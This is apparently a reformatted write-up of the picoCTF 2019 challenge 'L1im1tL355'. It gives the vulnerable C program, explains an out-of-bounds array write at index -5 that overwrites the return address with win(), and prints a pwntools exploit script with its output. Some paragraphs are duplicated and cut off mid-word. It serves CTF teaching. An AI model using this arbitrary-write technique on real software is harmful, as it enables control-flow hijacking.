# L1im1tL355

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EFEDD81F4030540A`
> Repository: Dvd848/CTFs
> Original path: 2019_picoCTF/L1im1tL355.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_picoCTF/L1im1tL355.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** picoCTF
**Difficulty:** 

## Description

This program declares an array on the stack, then allows us to write a DWORD to any array index. If we choose an index between 0 and 666/4, we'll end up writing to the array. However, the program does not check that we enter a legal index, and the index we request to write to can be larger than 666/4 or smaller than 0. Since the array is on the stack, the easiest way to exploit this is to provide a negative index and overwrite the function return address. In our case, we need to provide a value of -5 (found using trial and error). The program will execute array[-5] = value which is equivalent to *(int*)(array + ( (-5)*sizeof(int) ) ) = value. We'll provide the value of win(), which will prin

## Concept

This program declares an array on the stack, then allows us to write a DWORD to any array index. If we choose an index between 0 and 666/4, we'll end up writing to the array. However, the program does not check that we enter a legal index, and the index we request to write to can be larger than 666/4 or smaller than 0. Since the array is on the stack, the easiest way to exploit this is to provide a negative index and overwrite the function return address. In our case, we need to provide a value of -5 (found using trial and error). The program will execute array[-5] = value which is equivalent to *(int*)(array + ( (-5)*sizeof(int) ) ) = value. We'll provide the value of win(), which will prin

## Objective

Reproduce the documented solution for L1im1tL355 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Description:
- Solution:

## Tools

python, pwntools, file

## Phases

### analysis: Description:

Just pwn this program and get a flag.

```c
#include 
#include 
#include 

#define FLAG_BUFFER 128

void win() {
  char buf[FLAG_BUFFER];
  FILE *f = fopen("flag.txt","r");
  fgets(buf,FLAG_BUFFER,f);
  puts(buf);
  fflush(stdout);
}

void replaceIntegerInArrayAtIndex(unsigned int *array, int index, int value) {
   array[index] = value;
}

int main(int argc, char *argv[])
{
   int index;
   int value;
   int array[666];
   puts("Input the integer value you want to put in the array\n");
   scanf("%d",&value);
   fgetc(stdin);
   puts("Input the index in which you want to put the value\n");
   scanf("%d",&index);
   replaceIntegerInArrayAtIndex(array,index,value);
   exit(0);
}
```

### exploitation: Solution:

This program declares an array on the stack, then allows us to write a DWORD to any array index. If we choose an index between 0 and 666/4, we'll end up writing to the array. However, the program does not check that we enter a legal index, and the index we request to write to can be larger than 666/4 or smaller than 0. Since the array is on the stack, the easiest way to exploit this is to provide a negative index and overwrite the function return address. In our case, we need to provide a value

```python
# First, generate a pwntools template using:
# pwn template --host 2019shell1.picoctf.com --user dvdalt --path /problems/l1im1tl355_4_b2111fe5737c985221bac06a80d6d6c7/vuln

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     i386-32-little
# RELRO:    Partial RELRO
# Stack:    No canary found
# NX:       NX enabled
# PIE:      No PIE (0x8048000)

import os

if shell is not None:
    shell.set_working_directory(os.path.dirname(remote_path))

io = start()

io.sendlineafter("Input the integer value you want to put in the array", str(exe.symbols["win"]))
io.sendlineafter("Input the index in which you want to put the value", str(-5))

print io.recvall()
```

**Expected:** root@kali:/media/sf_CTFs/pico/L1im1tL355# python exploit.py
[*] '/media/sf_CTFs/pico/L1im1tL355/vuln'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x8048000)
[+] Connecting to 2019shell1.picoctf.com on port 22: Done
[*] dvdalt@2019shell1.picoctf.com:
    Distro    Ubuntu 18.04
    OS:       linux
    Arch:     amd64
    Version:  4.15.0
    ASLR:     Enabled
[+] Opening new channel: 'pwd': Done
[+] Receiving all data: Done (13B)
[*] Closed SSH channel with 2019shell1.picoctf.com
[*] Working directory: '/tmp/tmp.6XNY7d0Y0s'
[+] Opening new channel: 'ln -s /home/dvdalt/* .': Done
[+] Receiving all data: Done (0B)
[*] Closed SSH channel with 2019shell1.picoctf.com
[*] Working directory: '/problems/l1im1tl355_4_b2111fe5737c985221bac06a80d6d6c7'
[+] Starting remote process '/problems/l1im1tl355_4_b2111fe5737c985221bac06a80d6d6c7/vuln' on 2019shell1.picoctf.com: pid 1343635
[+] Receiving all data: Done (

## Source

- Repository: `Dvd848/CTFs`
- Path: `2019_picoCTF/L1im1tL355.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_picoCTF/L1im1tL355.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
